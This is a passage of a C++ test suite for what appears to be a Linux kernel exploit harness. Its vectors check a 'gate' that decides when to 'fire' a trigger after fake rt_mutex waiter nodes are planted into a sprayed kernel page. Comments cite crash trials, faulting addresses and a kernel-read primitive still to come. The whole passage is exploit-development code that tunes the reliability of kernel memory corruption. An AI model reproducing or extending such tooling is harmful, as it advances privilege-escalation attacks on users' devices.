                        v.safe ? "SAFE (ok)" : "UNSAFE (BAD)");
            assert(v.safe);
            assert(!predeposit_prio_veto(v, in.node_prio));
        }

        /* (A2) the seam ran once per end-to-end vector. */
        assert(gate_calls == 3);
        std::printf("coherence gate seam calls = %zu\n", gate_calls);
    }

    // ---- pass8 (DIAGNOSIS20): +0x38 readability vectors --------------------
    // Trial 74's fatal load is LDR x9,[x8,#0x38] - the waiter->lock word
    // (rtmutex.c:537 compare / :579 follow / the top_waiter BUG_ON load at
    // rtmutex_common.h:60). The planter stamps every node's +0x38 with its own
    // lock VA, but nothing checked at FIRE time that the word still lands
    // inside the owned spray extent - a stamp-to-fire recycle leaves the walk
    // following a foreign pointer (the md_history garbage-VA family). The
    // load-only replay cannot see the class either: with rb_leftmost=0 the
    // top_waiter BUG_ON load never runs in the model. plus38_readability + the
    // walk_gate upgrade make the contract a pre-fire finding; these vectors
    // pin the helper matrix, the gate flip, the additive-only rule and the
    // predeposit veto interaction.
    {
        /* (D0) the pure helper matrix: interior + both edges ok; zero target,
         * outside-owned and an unset extent fail closed with distinct whys. */
        assert(plus38_readability(kLock, kPage, kPage + 0x8000).ok);
        assert(plus38_readability(kPage, kPage, kPage + 0x8000).ok); /* lo edge */
        assert(plus38_readability(kPage + 0x7FF8, kPage, kPage + 0x8000).ok); /* hi edge */
        assert(!plus38_readability(0, kPage, kPage + 0x8000).ok);
        assert(std::strcmp(plus38_readability(0, kPage, kPage + 0x8000).why,
                           "plus38-null") == 0);
        assert(!plus38_readability(kPage - 8, kPage, kPage + 0x8000).ok);
        assert(std::strcmp(plus38_readability(kPage - 8, kPage, kPage + 0x8000).why,
                           "plus38-outside-owned") == 0);
        assert(!plus38_readability(kPage + 0x8000, kPage, kPage + 0x8000).ok); /* hi exclusive */
        assert(!plus38_readability(kLock, 0, 0).ok /* fail closed: no extent */);
        assert(std::strcmp(plus38_readability(kLock, 0, 0).why,
                           "plus38-no-range") == 0);

        std::size_t gate_calls = 0;
        const auto counted_gate = [&gate_calls](const GateIn &in) {
            gate_calls++;
            return walk_gate(in);
        };

        /* (D1) clean sentinel plant, +0x38 OUTSIDE the owned extent: the
         * replay comes back SAFE (invisible class), so the contract must flip
         * it. Main phase => the veto stands on BOTH baseline words. */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.task_prio = 139;
            in.node_lock = kPage - 8; /* foreign-but-plausible VA */
            Verdict v = counted_gate(in);
            std::printf("\nplus38 (outside owned): replay-flip=%s "
                        "field=%s why=%s -> %s\n",
                        v.safe ? "SAFE (BAD)" : "UNSAFE (ok)",
                        v.field ? v.field : "-",
                        v.why ? v.why : "-",
                        predeposit_prio_veto(v, in.node_prio) ? "VETO (ok)"
                                                              : "proceed (BAD)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "owner+0x38") == 0);
            assert(v.src != nullptr && std::strcmp(v.src, "prewalk") == 0);
            assert(v.why != nullptr &&
                   std::strcmp(v.why, "plus38-outside-owned") == 0);
            assert(v.phase == WalkPhase::Main);
            assert(v.va == kNode + kWLock && v.val == kPage - 8);
            assert(predeposit_prio_baseline(in.node_prio));
            assert(predeposit_prio_veto(v, in.node_prio)); /* stands */
            assert(predeposit_prio_veto(v, kPredepositTemplatePrio)); /* template too */
        }

        /* (D2) zero +0x38 word: fail closed (plus38-null). */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.node_lock = 0;
            Verdict v = counted_gate(in);
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "owner+0x38") == 0);
            assert(v.why != nullptr &&
                   std::strcmp(v.why, "plus38-null") == 0);
        }

        /* (D3) ADDITIVE ONLY: an already-unsafe replay keeps its own finding -
         * the upgrade fires on SAFE walks only (the pass7.4 rule). S9 shape
         * (node_prio=200 > task_prio => leftmost insert => the wake closure)
         * PLUS a bad +0x38: the finding stays the wake closure, not owner+0x38. */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 200;
            in.task_prio = 121;
            in.node_lock = kPage - 8;
            Verdict v = counted_gate(in);
            std::printf("plus38 (additive rule): field=%s phase=%s\n",
                        v.field ? v.field : "-",
                        v.phase == WalkPhase::WakeContinuation ? "wake"
                                                               : "main");
            assert(!v.safe);
            assert(v.phase == WalkPhase::WakeContinuation);
            assert(v.field == nullptr ||
                   std::strcmp(v.field, "owner+0x38") != 0);
        }

        /* (D4) coherent + inside-extent + sentinel: unchanged SAFE, no
         * regression under the new guard (the B2 contract re-pinned). */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.task_prio = 139;
            Verdict v = counted_gate(in);
            std::printf("plus38 (healthy plant): %s\n",
                        v.safe ? "SAFE (ok)" : "UNSAFE (BAD)");
            assert(v.safe);
            assert(!predeposit_prio_veto(v, in.node_prio));
        }

        /* (D5) the seam ran once per end-to-end vector. */
        assert(gate_calls == 4);
        std::printf("plus38 gate seam calls = %zu\n", gate_calls);
    }

    // ---- pass9 (DIAGNOSIS21): full-chain containment vectors ---------------
    // Trial 75: both DIAGNOSIS20 single-hop stamps returned verdict=ok, yet the
    // sched_setattr walk still died deeper (x8=0x5dd7376720-class garbage base,
    // LDR x9,[x8,#0x38]). The kernel follows MULTIPLE hops; the gate must now
    // contain the WHOLE chain. These vectors pin the spec matrix: (a) hop-1
    // valid / hop-2 garbage -> bad with the correct link/field stamp; (b) fully
    // contained chain -> ok with the exact hop count; (c) cycle beyond the
    // allowed self-edge -> bad link=cycle; plus the production-shape pin, the
    // self-edge tolerance, the bound, the whitelist terminus, the entry/zero/
    // window fail-closed edges and the exact stamp formats.
    {
        /* Synthetic page mirror of the device reader: range-check BEFORE any
         * offset mapping (a foreign VA must fail closed, never alias onto our
         * bytes), then resolve va-page-base + field offset. */
        struct ChainPage {
            std::uint8_t bytes[0x8000];
            ChainPage() { std::memset(bytes, 0, sizeof(bytes)); }
            void w(std::uint64_t va, std::size_t off, std::uint64_t v) {
                put64(bytes, static_cast<std::size_t>(va - kPage) + off, v);
            }
            bool rd(std::uint64_t va, std::size_t off,
                    std::uint64_t &out) const {
                if (va < kPage || va >= kPage + sizeof(bytes)) return false;
                const std::size_t o =
                        static_cast<std::size_t>(va - kPage) + off;
                if (o + sizeof(out) > sizeof(bytes)) return false;
                std::memcpy(&out, bytes + o, sizeof(out));
                return true;
            }
        };
        constexpr std::uint64_t kL2 = kPage + 0x2100;   /* second lock slot */
        constexpr std::uint64_t kT1 = kPage + 0x3000;   /* owner task 1 */
        constexpr std::uint64_t kT2 = kPage + 0x3100;   /* owner task 2 */
        constexpr std::uint64_t kW2 = kPage + 0x3B00;   /* waiter 2 */
        /* THE trial-74 fault value: the slab-freelist-class garbage base the
         * kernel dereferenced at +0x38. Used verbatim as the hop-2 payload. */
        constexpr std::uint64_t kGarbage = 0x5dd7376720ULL;
        const std::uint64_t lo = kPage;
        const std::uint64_t hi = kPage + 0x8000;

        /* (E0) production-shape pin: every planted header stamps owner=0 ->
         * the clean rtmutex.c:697 terminus after ONE inspected hop, and the
         * exact ok stamp format. */
        {
            ChainPage cp;
            cp.w(kLock, kLockOwner, 0);
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            std::printf("\nfull-chain (E0 production shape): ok=%d hops=%zu\n",
                        (int) v.ok, v.hops);
            assert(v.ok);
            assert(v.hops == 1);
            char line[256];
            full_chain_stamp_line(line, sizeof(line), "sched_setattr", v,
                                  lo, hi);
            assert(std::strcmp(line,
                               "DIAGNOSIS21 entry=sched_setattr hops=1 "
                               "verdict=ok") == 0);
            std::printf("  %s\n", line);
        }

        /* (E1) spec case (a): hop 1 VALID (owner in-extent), hop 2 GARBAGE -
         * the task's pi_wait-list head carries the trial-74 x8 value. Must be
         * bad with link=2 field=pi_lock and the EXACT stamp format. */
        {
            ChainPage cp;
            cp.w(kLock, kLockOwner, kT1);
            cp.w(kT1, kTPiBlockedOn, kGarbage);
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            std::printf("full-chain (E1 hop-2 garbage): ok=%d field=%s "
                        "link=%zu value=%016llx\n",
                        (int) v.ok, v.fail.field ? v.fail.field : "?",
                        v.fail.link, (unsigned long long) v.fail.value);
            assert(!v.ok);
            assert(v.hops == 2);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "pi_lock") == 0);
            assert(v.fail.link == 2);
            assert(v.fail.value == kGarbage);
            assert(!v.fail.cycle);
            char line[256];
            full_chain_stamp_line(line, sizeof(line), "sched_setattr", v,
                                  lo, hi);
            assert(std::strcmp(
                    line,
                    "DIAGNOSIS21 entry=sched_setattr hops=2 verdict=bad "
                    "link=2 field=pi_lock value=0000005dd7376720 "
                    "expected=[ffffff88e0630000,ffffff88e0638000)") == 0);
            std::printf("  %s\n", line);
        }

        /* (E2) spec case (b): fully-contained two-level chain -> ok with the
         * EXACT hop count. Inspections: owner(L1)[1] blocked(T1)[2]
         * plus38(W1)[3] next[4] prev[5] owner(L2)=0 terminus[6]. */
        {
            ChainPage cp;
            cp.w(kLock, kLockOwner, kT1);
            cp.w(kT1, kTPiBlockedOn, kNode); /* W1 */
            cp.w(kNode, kWLock, kL2);        /* the reached lock */
            cp.w(kNode, kWRight, 0);
            cp.w(kNode, kWLeft, 0);
            cp.w(kL2, kLockOwner, 0);        /* clean terminus */
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            std::printf("full-chain (E2 contained 2-level): ok=%d hops=%zu\n",
                        (int) v.ok, v.hops);
            assert(v.ok);
            assert(v.hops == 6);
        }

        /* (E3) spec case (c): a cycle BEYOND any self-edge - the second-level
         * waiter's +0x38 points back at the already-visited entry lock. Bad,
         * stamped with the link=cycle token. Trace: owner(T1)[1] blocked(W1)
         * [2] plus38(L2)[3] next[4] prev[5] | owner(T2)[6] blocked(W2)[7]
         * plus38(L1)[8] next[9] prev[10] -> L1 revisit => cycle at hop 10. */
        {
            ChainPage cp;
            cp.w(kLock, kLockOwner, kT1);
            cp.w(kT1, kTPiBlockedOn, kNode);   /* W1 */
            cp.w(kNode, kWLock, kL2);          /* -> L2 */
            cp.w(kL2, kLockOwner, kT2);
            cp.w(kT2, kTPiBlockedOn, kW2);     /* W2 */
            cp.w(kW2, kWLock, kLock);          /* -> BACK to the entry lock */
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            std::printf("full-chain (E3 cycle): ok=%d cycle=%d field=%s "
                        "hops=%zu\n",
                        (int) v.ok, (int) v.fail.cycle,
                        v.fail.field ? v.fail.field : "?", v.hops);
            assert(!v.ok);
            assert(v.fail.cycle);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "plus38") == 0);
            assert(v.fail.value == kLock);
            assert(v.hops == 10);
            char line[256];
            full_chain_stamp_line(line, sizeof(line), "requeue", v, lo, hi);
            assert(std::strstr(line, "verdict=bad") != nullptr);
            assert(std::strstr(line, "link=cycle") != nullptr);
            std::printf("  %s\n", line);
        }

        /* (E4) the ALLOWED self-edge: a waiter's tree link pointing INSIDE its
         * own span (the planter's RB_CLEAR_NODE self-parent pattern) registers
         * no visit and must NOT trip the cycle rule - the chain still comes
         * back ok with the same hop count as (E2). */
        {
            ChainPage cp;
            cp.w(kLock, kLockOwner, kT1);
            cp.w(kT1, kTPiBlockedOn, kNode);
            cp.w(kNode, kWLock, kL2);
            cp.w(kNode, kWRight, kNode + 0x08); /* self-edge: inside W1's span */
            cp.w(kNode, kWLeft, 0);
            cp.w(kL2, kLockOwner, 0);
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            std::printf("full-chain (E4 self-edge tolerated): ok=%d hops=%zu\n",
                        (int) v.ok, v.hops);
            assert(v.ok);
            assert(v.hops == 6);
            assert(!v.fail.cycle);
        }

        /* (E5) the BOUND: six distinct levels = 16+ visited objects; the walk
         * fails closed at the cap instead of looping. */
        {
            ChainPage cp;
            constexpr std::uint64_t kBaseL = kPage + 0x2000;
            constexpr std::uint64_t kBaseT = kPage + 0x4000;
            constexpr std::uint64_t kBaseW = kPage + 0x5000;
            for (std::size_t i = 0; i < 6; i++) {
                const std::uint64_t l = kBaseL + i * 0x100;
                const std::uint64_t t = kBaseT + i * 0x100;
                const std::uint64_t w = kBaseW + i * 0x60;
                cp.w(l, kLockOwner, t);
                cp.w(t, kTPiBlockedOn, w);
                cp.w(w, kWLock, i + 1 < 6 ? kBaseL + (i + 1) * 0x100 : 0);
                cp.w(w, kWRight, 0);
                cp.w(w, kWLeft, 0);
            }
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kBaseL, rd, lo, hi);
            std::printf("full-chain (E5 bound): ok=%d field=%s hops=%zu\n",
                        (int) v.ok, v.fail.field ? v.fail.field : "?", v.hops);
            assert(!v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "bound") == 0);
        }

        /* (E6) the image-task whitelist: an owner inside [wl_lo, wl_hi) is an
         * ACCEPTED TERMINUS (known-empty pi_wait list; the kernel exits at
         * [10]-[13]); an owner outside BOTH regions fails closed. */
        {
            ChainPage cp;
            constexpr std::uint64_t kImgTask = kPage + 0x88000; /* outside page */
            cp.w(kLock, kLockOwner, kImgTask);
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict okw =
                    full_chain_gate(kLock, rd, lo, hi, kPage + 0x80000,
                                    kPage + 0x90000);
            std::printf("full-chain (E6 whitelist terminus): ok=%d hops=%zu\n",
                        (int) okw.ok, okw.hops);
            assert(okw.ok);
            assert(okw.hops == 1);
            /* no whitelist => the same word fails closed */
            const FullChainVerdict nonw = full_chain_gate(kLock, rd, lo, hi);
            assert(!nonw.ok);
            assert(nonw.fail.field != nullptr &&
                   std::strcmp(nonw.fail.field, "owner") == 0);
            assert(nonw.fail.value == kImgTask);
        }

        /* (E7) entry identity fail-closed: zero / out-of-extent handoff. */
        {
            ChainPage cp;
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict z = full_chain_gate(0, rd, lo, hi);
            assert(!z.ok && z.hops == 0);
            assert(z.fail.field != nullptr &&
                   std::strcmp(z.fail.field, "entry") == 0);
            const FullChainVerdict o =
                    full_chain_gate(kPage - 8, rd, lo, hi);
            assert(!o.ok && o.fail.value == kPage - 8);
            assert(o.fail.field != nullptr &&
                   std::strcmp(o.fail.field, "entry") == 0);
        }

        /* (E8) plus38 zero at depth: fail closed (the pass8 contract kept at
         * EVERY depth - a planted node always stamps its lock VA). */
        {
            ChainPage cp;
            cp.w(kLock, kLockOwner, kT1);
            cp.w(kT1, kTPiBlockedOn, kNode);
            cp.w(kNode, kWLock, 0); /* recycled/unplanted */
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            assert(!v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "plus38") == 0);
            assert(v.fail.value == 0);
            assert(v.hops == 3);
        }

        /* (E9) window-unrepresentable: the owner task sits near the page top
         * so its +0xA18 word falls outside the chunk - the reader returns
         * false and the walker fails closed AT THAT FIELD. */
        {
            ChainPage cp;
            constexpr std::uint64_t kTopTask = kPage + 0x7800;
            cp.w(kLock, kLockOwner, kTopTask);
            const auto rd = [&cp](std::uint64_t va, std::size_t off,
                                  std::uint64_t &out) {
                return cp.rd(va, off, out);
            };
            const FullChainVerdict v = full_chain_gate(kLock, rd, lo, hi);
            std::printf("full-chain (E9 window): ok=%d field=%s value=%016llx\n",
                        (int) v.ok, v.fail.field ? v.fail.field : "?",
                        (unsigned long long) v.fail.value);
            assert(!v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "pi_lock") == 0);
            assert(v.fail.value == kTopTask + kTPiBlockedOn);
        }
    }

    // ---- pass10 (DIAGNOSIS22): task-side containment vectors ----------------
    // Trial 76: page side perfect (hops=1 verdict=ok), walk still died inside
    // the syscall - the fault-carrier word came from a KERNEL-TASK pi field
    // (rt_mutex_adjust_pi: pi_lock -> pi_blocked_on -> waiter->lock +0x38;
    // requeue branch: victim pi_waiters tree). These vectors pin the spec
    // matrix against an injected reader over a synthetic task image:
    // (a) victim pi_blocked_on garbage -> bad wake_pi_blocked_on;
    // (b) victim pi_wait non-planted  -> bad wake_pi_wait;
    // (c) churn pi_blocked_on garbage -> bad churn_pi_blocked_on;
    // (d) all clean/planted           -> ok, fire allowed;
    // (e) unreadable                  -> bad value=unreadable;
    // plus the dormancy pin, the first-failure order, the identity-skip rule
    // and the exact appended stamp grammar.
    {
        /* Synthetic task_struct window: the device reader shape (range-check
         * the TASK VA, then resolve task-relative field offsets; anything
         * outside fails closed = unreadable). Victim identity = kInitTask
         * (the trial-76 WAKETASK task=ffffff802a79be80 class value); the
         * churn task sits elsewhere in the same window. */
        constexpr std::uintptr_t kWinLo = 0xffffff802a79b000ULL;
        constexpr std::size_t kWinBytes = 0x2000;
        constexpr std::uintptr_t kTv = kInitTask;      /* ...be80: off 0xe80 */
        constexpr std::uintptr_t kTc = kWinLo + 0x1500; /* churn task */
        constexpr std::uint64_t kGarbage2 = 0x5dd7376720ULL; /* trial-74 x8 */
        constexpr std::uint64_t kHeapWaiter = 0xffffff8011223340ULL; /* live kernel-heap waiter class */
        struct TaskWin {
            std::uint8_t bytes[kWinBytes];
            TaskWin() { std::memset(bytes, 0, sizeof(bytes)); }
            void w(std::uintptr_t va, std::size_t off, std::uint64_t v) {
                put64(bytes, static_cast<std::size_t>(va - kWinLo) + off, v);
            }
        } win;
        const auto trd = [&win](std::uintptr_t va, std::size_t off,
                                std::uint64_t &out) {
            if (va < kWinLo || va >= kWinLo + kWinBytes) return false;
            const std::size_t o = static_cast<std::size_t>(va - kWinLo) + off;
            if (o + sizeof(out) > kWinBytes) return false;
            std::memcpy(&out, win.bytes + o, sizeof(out));
            return true;
        };
        const TaskSideOffsets offs{kTPiLock, kTPiWaiters, kTPiBlockedOn};
        const std::uint64_t lo = kPage;                 /* owned extent = the */
        const std::uint64_t hi = kPage + 0x8000;        /* spray page span   */

        /* (T0) dormancy pin: the device-facing wrapper is DORMANT until a
         * real kernel-read primitive lands (kTaskSideReaderAvailable==false,
         * pregate.hpp pattern): verified=false => stamp token task=unverified
         * and the veto predicate (verified && !ok) NEVER fires - the
         * no-reader stall class is deliberately not reproduced. Flipping the
         * flag requires defining read_task_word(); this assert makes the
         * seam's state explicit in the suite. */
        {
            assert(!kTaskSideReaderAvailable);
            const TaskSideVerdict dv =
                    evaluate_task_side(kTv, kTc, lo, hi, offs);
            assert(!dv.verified && dv.ok);
            assert(!(dv.verified && !dv.ok)); /* veto predicate: never */
            FullChainVerdict pv{};
            pv.ok = true;
            pv.hops = 1;
            char line[256];
            full_chain_stamp_line(line, sizeof(line), "sched_setattr", pv,
                                  lo, hi, &dv);
            assert(std::strcmp(
                    line,
                    "DIAGNOSIS21 entry=sched_setattr hops=1 verdict=ok "
                    "task=unverified") == 0);
            std::printf("task-side (T0 dormant): %s\n", line);
        }

        /* (T1) spec case (a): victim pi_blocked_on carries the trial-74
         * garbage base -> bad wake_pi_blocked_on with the exact value. */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            win.w(kTv, kTPiBlockedOn, kGarbage2);
            const TaskSideVerdict v = task_side_gate(kTv, 0, trd, lo, hi, offs);
            std::printf("task-side (T1 wake_pi_blocked_on): ok=%d field=%s "
                        "value=%016llx\n",
                        (int) v.ok, v.fail.field ? v.fail.field : "?",
                        (unsigned long long) v.fail.value);
            assert(v.verified && !v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "wake_pi_blocked_on") == 0);
            assert(v.fail.value == kGarbage2 && !v.fail.unreadable);
            char line[256];
            FullChainVerdict pv{};
            pv.ok = true;
            pv.hops = 1;
            full_chain_stamp_line(line, sizeof(line), "sched_setattr", pv,
                                  lo, hi, &v);
            assert(std::strcmp(
                    line,
                    "DIAGNOSIS21 entry=sched_setattr hops=1 verdict=ok "
                    "task=bad field=wake_pi_blocked_on "
                    "value=0000005dd7376720") == 0);
            std::printf("  %s\n", line);
        }

        /* (T2) spec case (b): victim pi_waiters.rb_root.rb_node holds a
         * live-kernel-heap node (nonzero, non-planted) -> bad wake_pi_wait. */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            win.w(kTv, kTPiWaiters, kHeapWaiter); /* pi_blocked_on stays 0 */
            const TaskSideVerdict v = task_side_gate(kTv, 0, trd, lo, hi, offs);
            std::printf("task-side (T2 wake_pi_wait): ok=%d field=%s\n",
                        (int) v.ok, v.fail.field ? v.fail.field : "?");
            assert(v.verified && !v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "wake_pi_wait") == 0);
            assert(v.fail.value == kHeapWaiter);
        }

        /* (T3) spec case (c): churn task pi_blocked_on garbage -> bad
         * churn_pi_blocked_on (victim clean). */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            win.w(kTc, kTPiBlockedOn, kGarbage2);
            const TaskSideVerdict v = task_side_gate(kTv, kTc, trd, lo, hi, offs);
            std::printf("task-side (T3 churn_pi_blocked_on): ok=%d field=%s\n",
                        (int) v.ok, v.fail.field ? v.fail.field : "?");
            assert(v.verified && !v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "churn_pi_blocked_on") == 0);
            assert(v.fail.value == kGarbage2);
        }

        /* (T4) spec case (d): all clean -> ok, fire allowed. Two flavors:
         * every word zero (kernel fast-exit shapes) AND planted-in-extent
         * words (our own waiter/node values - controlled continuations). */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            const TaskSideVerdict z = task_side_gate(kTv, kTc, trd, lo, hi, offs);
            assert(z.verified && z.ok);
            assert(!(z.verified && !z.ok)); /* fire allowed */
            win.w(kTv, kTPiBlockedOn, kNode);  /* planted waiter, in extent */
            win.w(kTv, kTPiWaiters, kLock);    /* planted node head, in extent */
            win.w(kTc, kTPiBlockedOn, kIn0);   /* in-extent (page+0x100) */
            const TaskSideVerdict p = task_side_gate(kTv, kTc, trd, lo, hi, offs);
            std::printf("task-side (T4 clean/planted): ok=%d\n", (int) p.ok);
            assert(p.verified && p.ok);
            assert(!(p.verified && !p.ok)); /* fire allowed */
        }

        /* (T5) spec case (e): unreadable word -> fail closed with the
         * literal value=unreadable token. Two shapes: the task VA itself
         * outside the window, and a task at the window top whose +0xA18 word
         * falls past the chunk end (reader returns false AT that field). */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            const TaskSideVerdict o =
                    task_side_gate(kWinLo - 0x10, 0, trd, lo, hi, offs);
            assert(o.verified && !o.ok);
            assert(o.fail.field != nullptr &&
                   std::strcmp(o.fail.field, "wake_pi_lock") == 0);
            assert(o.fail.unreadable);
            char line[256];
            FullChainVerdict pv{};
            pv.ok = true;
            pv.hops = 1;
            full_chain_stamp_line(line, sizeof(line), "requeue", pv, lo, hi,
                                  &o);
            assert(std::strstr(line,
                               "task=bad field=wake_pi_lock "
                               "value=unreadable") != nullptr);
            std::printf("task-side (T5 unreadable): %s\n", line);
            /* window-top task: pi_lock readable, pi_blocked_on past the end */
            constexpr std::uintptr_t kTop = kWinLo + kWinBytes - 0x40;
            const TaskSideVerdict t =
                    task_side_gate(kTop, 0, trd, lo, hi, offs);
            assert(t.verified && !t.ok);
            assert(t.fail.field != nullptr &&
                   std::strcmp(t.fail.field, "wake_pi_lock") == 0);
            assert(t.fail.unreadable); /* +0x9EC already past kWinBytes-0x40 */
        }

        /* (T6) first-failure order pin (spec-pinned): victim subjects BEFORE
         * churn; within the victim, pi_lock readability precedes the
         * containment rules. Both-bad staging reports the FIRST field only. */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            win.w(kTv, kTPiBlockedOn, kGarbage2);
            win.w(kTc, kTPiBlockedOn, kHeapWaiter);
            const TaskSideVerdict v = task_side_gate(kTv, kTc, trd, lo, hi, offs);
            assert(v.verified && !v.ok);
            assert(v.fail.field != nullptr &&
                   std::strcmp(v.fail.field, "wake_pi_blocked_on") == 0);
        }

        /* (T7) identity-absent skip: no victim/churn identity => nothing to
         * verify => verified ok (never vetoes). The churn subject has no
         * pre-fire userspace identity source today; this pins the skip rule
         * the device glue relies on. */
        {
            std::memset(win.bytes, 0, sizeof(win.bytes));
            const TaskSideVerdict v = task_side_gate(0, 0, trd, lo, hi, offs);
            assert(v.verified && v.ok);
        }

        /* (T8) stamp grammar: the task token APPENDS to the page-side line
         * verbatim (spec req #3) - both verdict forms, page-bad keeps its
         * expected=[lo,hi) tail before the token. */
        {
            FullChainVerdict pb{}; /* page BAD: hop-2 garbage, E1 shape */
            pb.ok = false;
            pb.hops = 2;
            pb.fail.field = "pi_lock";
            pb.fail.link = 2;
            pb.fail.value = kGarbage2;
            TaskSideVerdict tok{}; /* task OK */
            tok.verified = true;
            tok.ok = true;
            char line[256];
            full_chain_stamp_line(line, sizeof(line), "sched_setattr", pb,
                                  lo, hi, &tok);
            assert(std::strcmp(
                    line,
                    "DIAGNOSIS21 entry=sched_setattr hops=2 verdict=bad "
                    "link=2 field=pi_lock value=0000005dd7376720 "
                    "expected=[ffffff88e0630000,ffffff88e0638000) task=ok") ==
                   0);
            std::printf("task-side (T8 append grammar): %s\n", line);
            /* legacy form unchanged when no task verdict is passed */
            FullChainVerdict pok{};
            pok.ok = true;
            pok.hops = 1;
            full_chain_stamp_line(line, sizeof(line), "requeue", pok, lo, hi);
            assert(std::strcmp(line,
                               "DIAGNOSIS21 entry=requeue hops=1 verdict=ok") ==
                   0);
        }
    }

    // ---- pass11 (DIAGNOSIS23): fail-closed unknown-veto vectors -------------
    // Spec req #2 stall-safety contract, all three regression cases: (1) the
    // recognized-clean baseline word -> proceed (not vetoed); (2) a recognized
    // planted shape -> proceed; (3) an unknown word -> veto + the stamp carries
    // the ACTUAL word. Plus the stamp-grammar pin, the bit-identical named-why
    // SAFE path, and the (B) dormancy math (a value-incapable reader would
    // veto every arm - why the flag stays false until a content read lands).
    {
        /* (U1) recognized-clean baseline -> PROCEED: a safe replay on either
         * baseline word never vetoes and never takes the unknown-stamp form. */
        {
            Verdict clean{};
            clean.safe = true;
            assert(!predeposit_prio_veto(clean, kPredepositTemplatePrio));
            assert(!predeposit_prio_veto(clean, 0xFFFFFFFFull));
            assert(!predeposit_unknown_veto(clean, kPredepositTemplatePrio));
            assert(!predeposit_unknown_veto(clean, 0xFFFFFFFFull));
        }

        /* (U2) recognized planted shape -> PROCEED: baseline word + wake
         * closure + NAMED why keeps the pass7.2 downgrade (trials-70/71/72:
         * the host-modeled plant shape must keep firing). */
        {
            for (const char *w : {"image-indexed", "user"}) {
                Verdict v{};
                v.safe = false;
                v.field = "wake_task->pi_lock";
                v.why = w;
                v.phase = WalkPhase::WakeContinuation;
                assert(!predeposit_prio_veto(v, kPredepositTemplatePrio));
                assert(!predeposit_prio_veto(v, 0xFFFFFFFFull));
                assert(!predeposit_unknown_veto(v, kPredepositTemplatePrio));
            }
        }

        /* (U3) unknown word -> VETO + the stamp contains the word, end-to-end
         * through the REAL replay: the device-shape factory (pass7.2 block) -
         * narrow image window at the base of init_task's page, so the state
         * load resolves as Image and the NEXT load (+0x9EC pi_lock) falls past
         * the window -> region miss -> why=unknown with val=0 (load misses
         * never read a value) and va = the unclassifiable address. The stamp
         * grammar replicates the glue (threads.cpp WALKGATE site). */
        {
            constexpr std::int32_t kDeviceTaskPrio = 139;
            GateIn in = fill_gate(0);
            in.node_prio = kPredepositTemplatePrio;
            in.task_prio = kDeviceTaskPrio;
            in.sw_task = kInitTask;
            in.sw_left = 0;
            in.img_base = kInitTask;
            in.img_end = kInitTask + 8;
            const Verdict v = walk_gate(in);
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "wake_task->pi_lock") == 0);
            assert(v.why != nullptr && std::strcmp(v.why, "unknown") == 0);
            assert(v.phase == WalkPhase::WakeContinuation);
            assert(predeposit_prio_veto(v, in.node_prio));
            assert(predeposit_unknown_veto(v, in.node_prio));
            const std::uint64_t word = unknown_stamp_word(v);
            assert(word == v.va && v.val == 0);
            assert(word == kInitTask + kTPiLock); /* the unclassifiable load VA */
            char unknown_why[32];
            char line[192];
            (void) snprintf(unknown_why, sizeof(unknown_why), "unknown-%016llx",
                            (unsigned long long) word);
            (void) snprintf(line, sizeof(line),
                            "WALKGATE arm_id=%d verdict=%s field=%s why=%s "
                            "src=predeposit node_prio=%016llx lock_root=%016llx "
                            "lock_owner=%016llx",
                            0, "VETO", v.field ? v.field : "-", unknown_why,
                            (unsigned long long) in.node_prio,
                            (unsigned long long) in.lock_root,
                            (unsigned long long) in.lock_owner);
            std::printf("unknown-veto stamp (U3): %s\n", line);
            assert(std::strstr(line, "verdict=VETO") != nullptr);
